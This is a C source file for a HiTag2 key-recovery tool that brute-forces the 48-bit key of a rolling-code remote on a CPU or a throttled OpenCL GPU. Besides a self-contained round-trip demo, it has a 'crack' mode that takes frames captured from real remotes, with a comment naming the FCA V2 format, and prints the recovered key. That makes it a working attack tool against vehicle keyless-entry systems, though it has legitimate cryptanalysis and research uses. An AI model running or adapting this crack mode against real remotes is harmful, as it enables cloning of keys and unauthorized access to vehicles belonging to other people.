// HiTag2 "Hell" key-recovery demo — standalone round-trip with a live progress
// readout and two back-ends:
//    cpu : qDoctor's portable CPU oracle (hitag2hell_recover_cpu_ex)
//    gpu : an OpenCL port of qDoctor's Vulkan/Metal bitslice kernel, with a
//          duty-cycle throttle so it uses only ~N% of the GPU.
//
// It picks a known 48-bit key, runs the forward HiTag2 authenticator to make
// two rolling "hops", then recovers the key from those hops and verifies.
//
// Usage:  hitag2_demo [cpu|gpu] [gpu%%] [keyhex]
//   e.g.  hitag2_demo gpu 50           (default: gpu at 50% duty cycle)
//         hitag2_demo cpu
#define CL_TARGET_OPENCL_VERSION 120
#include <CL/cl.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <pthread.h>

#include "hitag2hell.h"

#ifdef _WIN32
#include <windows.h>
static double now_ms(void){ LARGE_INTEGER f,c; QueryPerformanceFrequency(&f); QueryPerformanceCounter(&c); return 1000.0*(double)c.QuadPart/(double)f.QuadPart; }
static void sleep_ms(unsigned ms){ Sleep(ms); }
#else
#include <unistd.h>
#include <time.h>
static double now_ms(void){ struct timespec t; clock_gettime(CLOCK_MONOTONIC,&t); return t.tv_sec*1000.0 + t.tv_nsec/1e6; }
static void sleep_ms(unsigned ms){ usleep(ms*1000u); }
#endif

#ifndef KERNEL_PATH
#define KERNEL_PATH "hitag2hell.cl"
#endif

#define MAXS HITAG2HELL_MAX_STATES
#define I1   HITAG2HELL_I1_SPAN

/* Progress cadence: a newline status line every N seconds (good for SSH/logs).
 * Override with $HITAG2_PROGRESS_SEC (default 20). */
static unsigned progress_interval_ms(void){
    const char* e=getenv("HITAG2_PROGRESS_SEC");
    double s = e ? atof(e) : 20.0; if(s<1) s=1;
    return (unsigned)(s*1000.0);
}
static void status_line(const char* tag, uint32_t done, uint32_t total, double states_busy, double wall_s){
    double f = total ? (double)done/(double)total : 0.0; if(f>1)f=1;
    double cand_rate = wall_s>0 ? (double)done/wall_s : 0.0;
    double eta = cand_rate>0 ? ((double)total-(double)done)/cand_rate : -1.0;
    printf("[%s] %5.1f%%  %u/%u cand", tag, f*100.0, done, total);
    if(states_busy>=0) printf("  %.1fM states/s", states_busy/1e6);
    printf("  elapsed %.0fs", wall_s);
    if(eta>=0) printf("  ETA ~%.0fs", eta);
    printf("\n"); fflush(stdout);
}

/* Host-side verify of a raw kernel state (tries uid and ~uid). Mirrors
 * hitag2hell_vulkan.c:hitag2hell_verify_state. */
static int verify_state(const Hitag2HellRequest* req, uint64_t raw,
                        uint64_t* key_out, uint32_t* uid_out){
    const uint32_t uids[2] = { req->uid, ~req->uid };
    const uint64_t init = hitag2hell_finish_state(raw);
    for(int u=0;u<2;u++){
        const uint64_t key = hitag2hell_equiv_key(init, uids[u], req->cnt, req->btn);
        if(hitag2hell_authenticator(key, uids[u], req->cnt, req->btn) != req->hop) continue;
        if(req->has_second &&
           hitag2hell_authenticator(key, uids[u], req->cnt2, req->btn2?req->btn2:req->btn) != req->hop2)
            continue;
        *key_out = key; *uid_out = uids[u]; return 1;
    }
    return 0;
}

/* ---------------- CPU back-end ---------------- */
typedef struct { Hitag2HellRequest req; Hitag2HellResult out; volatile int32_t cancel; uint64_t prog; volatile int done; int rc; } CpuJob;
static void* cpu_thread(void* p){ CpuJob* j=(CpuJob*)p; j->rc = hitag2hell_recover_cpu_ex(&j->req,&j->out,&j->cancel,&j->prog); j->done=1; return NULL; }

static int run_cpu(const Hitag2HellRequest* req, Hitag2HellResult* out){
    CpuJob j; memset(&j,0,sizeof j); j.req=*req;
    pthread_t th; pthread_create(&th,NULL,cpu_thread,&j);
    double w0=now_ms(), last=now_ms(); unsigned iv=progress_interval_ms();
    status_line("CPU",0,100,-1,0);
    while(!j.done){
        if(now_ms()-last>=iv){
            uint64_t p=j.prog; uint32_t pct=(uint32_t)(p>>56); if(pct>100)pct=100;
            status_line("CPU",pct,100,-1,(now_ms()-w0)/1000.0); last=now_ms();
        }
        sleep_ms(200);
    }
    pthread_join(th,NULL);
    status_line("CPU",100,100,-1,(now_ms()-w0)/1000.0);
    *out=j.out; return j.rc;
}

/* ---------------- GPU (OpenCL) back-end ---------------- */
static char* slurp(const char* path, size_t* len){
    FILE* f=fopen(path,"rb"); if(!f) return NULL;
    fseek(f,0,SEEK_END); long n=ftell(f); fseek(f,0,SEEK_SET);
    char* b=malloc(n+1); if(!b){fclose(f);return NULL;}
    size_t rd=fread(b,1,n,f); fclose(f); b[rd]=0; if(len)*len=rd; return b;
}

static int pick_gpu(cl_platform_id* pout, cl_device_id* dout){
    cl_platform_id plats[8]; cl_uint np=0;
    if(clGetPlatformIDs(8,plats,&np)!=CL_SUCCESS||np==0) return -1;
    for(cl_uint i=0;i<np;i++){
        cl_device_id d; cl_uint nd=0;
        if(clGetDeviceIDs(plats[i],CL_DEVICE_TYPE_GPU,1,&d,&nd)==CL_SUCCESS && nd>0){
            *pout=plats[i]; *dout=d; return 0;
        }
    }
    return -1;
}

#define CK(x) do{ cl_int _e=(x); if(_e!=CL_SUCCESS){ fprintf(stderr,"\n[CL] error %d at %s:%d\n",_e,__FILE__,__LINE__); return -2; } }while(0)

static int run_gpu(const Hitag2HellRequest* req, Hitag2HellResult* out, int throttle_pct){
    uint64_t* cand46 = malloc(sizeof(uint64_t)*(1u<<20));
    if(!cand46) return -1;
    uint32_t ncand = hitag2hell_layer0(req->hop, cand46, 1u<<20);
    if(ncand==0){ free(cand46); printf("layer0 produced 0 candidates\n"); return 0; }
    uint32_t* cand2 = malloc(sizeof(uint32_t)*2u*ncand);
    for(uint32_t i=0;i<ncand;i++){ cand2[2*i]=(uint32_t)(cand46[i]&0xFFFFFFFFu); cand2[2*i+1]=(uint32_t)((cand46[i]>>32)&0xFFFFu); }
    uint32_t ks[32]; hitag2hell_bitslice_keystream(req->hop, ks);
    printf("layer-0 candidates: %u  (grid y=i1 span %u)\n", ncand, (unsigned)I1);

    cl_platform_id plat; cl_device_id dev;
    if(pick_gpu(&plat,&dev)!=0){ fprintf(stderr,"no OpenCL GPU device found\n"); free(cand2); free(cand46); return -1; }
    char dn[256]={0}; clGetDeviceInfo(dev,CL_DEVICE_NAME,sizeof dn,dn,NULL);
    cl_uint cus=0; clGetDeviceInfo(dev,CL_DEVICE_MAX_COMPUTE_UNITS,sizeof cus,&cus,NULL);
    printf("GPU: %s (%u CUs)   throttle=%d%% duty\n", dn, cus, throttle_pct);

    cl_int err;
    cl_context ctx=clCreateContext(NULL,1,&dev,NULL,NULL,&err); CK(err);
    cl_command_queue q=clCreateCommandQueue(ctx,dev,0,&err); CK(err);
    /* kernel path: $HITAG2_KERNEL, else compiled-in KERNEL_PATH, else cwd */
    size_t klen; char* ksrc=NULL; const char* kpath=NULL;
    const char* env=getenv("HITAG2_KERNEL");
    const char* tries[3]={ env, KERNEL_PATH, "hitag2hell.cl" };
    for(int t=0;t<3;t++){ if(tries[t] && (ksrc=slurp(tries[t],&klen))){ kpath=tries[t]; break; } }
    if(!ksrc){ fprintf(stderr,"cannot read kernel (tried $HITAG2_KERNEL, %s, ./hitag2hell.cl)\n",KERNEL_PATH); return -1; }
    (void)kpath;
    cl_program prog=clCreateProgramWithSource(ctx,1,(const char**)&ksrc,&klen,&err); CK(err);
    err=clBuildProgram(prog,1,&dev,"-cl-fast-relaxed-math",NULL,NULL);
    if(err!=CL_SUCCESS){
        size_t ll=0; clGetProgramBuildInfo(prog,dev,CL_PROGRAM_BUILD_LOG,0,NULL,&ll);
        char* log=malloc(ll+1); clGetProgramBuildInfo(prog,dev,CL_PROGRAM_BUILD_LOG,ll,log,NULL); log[ll]=0;
        fprintf(stderr,"\n[CL] build failed:\n%s\n",log); free(log); return -2;
    }
    cl_kernel k=clCreateKernel(prog,"hitag2hell_search",&err); CK(err);

    cl_mem ks_b   = clCreateBuffer(ctx,CL_MEM_READ_ONLY|CL_MEM_COPY_HOST_PTR,sizeof ks,ks,&err); CK(err);
    cl_mem cand_b = clCreateBuffer(ctx,CL_MEM_READ_ONLY|CL_MEM_COPY_HOST_PTR,sizeof(uint32_t)*2u*ncand,cand2,&err); CK(err);
    cl_mem match_b= clCreateBuffer(ctx,CL_MEM_READ_WRITE,sizeof(uint32_t)*2u*MAXS,NULL,&err); CK(err);
    uint32_t zero=0;
    cl_mem found_b= clCreateBuffer(ctx,CL_MEM_READ_WRITE|CL_MEM_COPY_HOST_PTR,sizeof zero,&zero,&err); CK(err);
    CK(clSetKernelArg(k,0,sizeof ks_b,&ks_b));
    CK(clSetKernelArg(k,1,sizeof cand_b,&cand_b));
    CK(clSetKernelArg(k,2,sizeof match_b,&match_b));
    CK(clSetKernelArg(k,3,sizeof found_b,&found_b));

    const uint32_t tile=2048, local=64, cap=MAXS;
    uint32_t validated=0; int found=0;
    double t_busy=0; uint64_t states=0;
    double w0=now_ms(), last=now_ms(); unsigned iv=progress_interval_ms();
    status_line("GPU",0,ncand,-1,0);

    for(uint32_t base=0; base<ncand && !found; base+=tile){
        uint32_t count = (base+tile<=ncand) ? tile : (ncand-base);
        CK(clSetKernelArg(k,4,sizeof base,&base));
        CK(clSetKernelArg(k,5,sizeof count,&count));
        CK(clSetKernelArg(k,6,sizeof cap,&cap));
        size_t gx = ((count+local-1u)/local)*local;
        size_t gws[2]={gx,(size_t)I1}, lws[2]={local,1};
        double a=now_ms();
        CK(clEnqueueNDRangeKernel(q,k,2,NULL,gws,lws,0,NULL,NULL));
        CK(clFinish(q));
        double dt=now_ms()-a; t_busy+=dt; states += (uint64_t)count*(uint64_t)I1;

        uint32_t fn=0; CK(clEnqueueReadBuffer(q,found_b,CL_TRUE,0,sizeof fn,&fn,0,NULL,NULL));
        if(fn>cap) fn=cap;
        if(fn>validated){
            uint32_t m=fn-validated; uint32_t* mm=malloc(sizeof(uint32_t)*2u*fn);
            CK(clEnqueueReadBuffer(q,match_b,CL_TRUE,0,sizeof(uint32_t)*2u*fn,mm,0,NULL,NULL));
            for(uint32_t i=validated;i<fn;i++){
                uint64_t raw=(uint64_t)mm[2*i]|((uint64_t)mm[2*i+1]<<32);
                uint64_t key; uint32_t uid;
                if(verify_state(req,raw,&key,&uid)){ out->key=key; out->uid=uid; found=1; break; }
            }
            validated=fn; free(mm); (void)m;
        }
        uint32_t done = base+count;
        double cps = t_busy>0 ? (double)states/(t_busy/1000.0) : -1;
        if(now_ms()-last>=iv || done>=ncand || found){
            status_line("GPU", done, ncand, cps, (now_ms()-w0)/1000.0); last=now_ms();
        }

        /* duty-cycle throttle: idle so GPU is busy ~throttle_pct of wall time */
        if(!found && throttle_pct>0 && throttle_pct<100){
            double idle = dt * (100.0-throttle_pct)/(double)throttle_pct;
            if(idle>=1.0) sleep_ms((unsigned)idle);
        }
    }
    printf("\n");
    out->states_tested = validated; out->keys_tried = validated*2u;

    clReleaseMemObject(ks_b); clReleaseMemObject(cand_b); clReleaseMemObject(match_b); clReleaseMemObject(found_b);
    clReleaseKernel(k); clReleaseProgram(prog); clReleaseCommandQueue(q); clReleaseContext(ctx);
    free(ksrc); free(cand2); free(cand46);
    return found?1:0;
}

int main(int argc, char** argv){
    const char* mode = (argc>1)? argv[1] : "gpu";
    Hitag2HellRequest req; memset(&req,0,sizeof req);
    Hitag2HellResult out; memset(&out,0,sizeof out);
    int throttle=100, is_crack=0;
    uint32_t cnt, cnt2; uint8_t btn, btn2;

    if(!strcmp(mode,"crack")){
        /* crack <uidHex> <cnt1Hex> <btn1Hex> <auth1Hex> <cnt2Hex> <btn2Hex> <auth2Hex> [gpu%]
         * FCA V2: cnt=CNTRL10, btn=BTN4, auth=AUTH32 (keystream). nonce=cnt<<4|btn (epoch 0). */
        if(argc<9){ fprintf(stderr,"usage: %s crack <uid> <cnt1> <btn1> <auth1> <cnt2> <btn2> <auth2> [gpu%%]\n",argv[0]); return 2; }
        is_crack=1;
        req.uid =(uint32_t)strtoul(argv[2],NULL,16);
        req.cnt =(uint32_t)strtoul(argv[3],NULL,16); req.btn =(uint8_t)strtoul(argv[4],NULL,16);
        req.hop =(uint32_t)strtoul(argv[5],NULL,16);
        req.cnt2=(uint32_t)strtoul(argv[6],NULL,16); req.btn2=(uint8_t)strtoul(argv[7],NULL,16);
        req.hop2=(uint32_t)strtoul(argv[8],NULL,16); req.has_second=1;
        throttle=(argc>9)? atoi(argv[9]) : 100;
        cnt=req.cnt; btn=req.btn; cnt2=req.cnt2; btn2=req.btn2;
        printf("=== HiTag2 crack (captured frames) ===\n");
        printf("uid=%08X  f1[cnt %X btn %X]=%08X   f2[cnt %X btn %X]=%08X\n",
               req.uid, cnt, btn, req.hop, cnt2, btn2, req.hop2);
    } else {
        throttle = (argc>2)? atoi(argv[2]) : 50;
        uint64_t key = ((argc>3)? strtoull(argv[3],NULL,16) : 0xC0FFEE123456ULL) & 0xFFFFFFFFFFFFULL;
        req.uid=0x9ABCDEF0u; cnt=0x0055u; cnt2=0x0056u; btn=2;
        req.hop  = hitag2hell_authenticator(key,req.uid,cnt,btn);
        req.hop2 = hitag2hell_authenticator(key,req.uid,cnt2,btn);
        req.cnt=cnt; req.btn=btn; req.cnt2=cnt2; req.btn2=btn; req.has_second=1;
        printf("=== HiTag2 Hell demo (%s) ===\n", mode);
        printf("forward : key=%012llX uid=%08X  ->  hop[cnt %u]=%08X  hop2[cnt %u]=%08X\n",
               (unsigned long long)key, req.uid, cnt, req.hop, cnt2, req.hop2);
    }

    double t0=now_ms();
    int rc = (!is_crack && !strcmp(mode,"cpu")) ? run_cpu(&req,&out) : run_gpu(&req,&out,throttle);
    double secs=(now_ms()-t0)/1000.0;

    if(rc==1){
        uint32_t chk=hitag2hell_authenticator(out.key,out.uid,cnt,btn);
        printf("RECOVERED key=%012llX uid=%08X  in %.2fs\n", (unsigned long long)out.key, out.uid, secs);
        printf("verify  : authenticator=%08X vs hop=%08X -> %s   (states checked=%u)\n",
               chk, req.hop, (chk==req.hop)?"MATCH":"MISMATCH", out.states_tested);
        return (chk==req.hop)?0:2;
    }
    printf("NOT FOUND (rc=%d) in %.2fs\n", rc, secs);
    return 1;
}
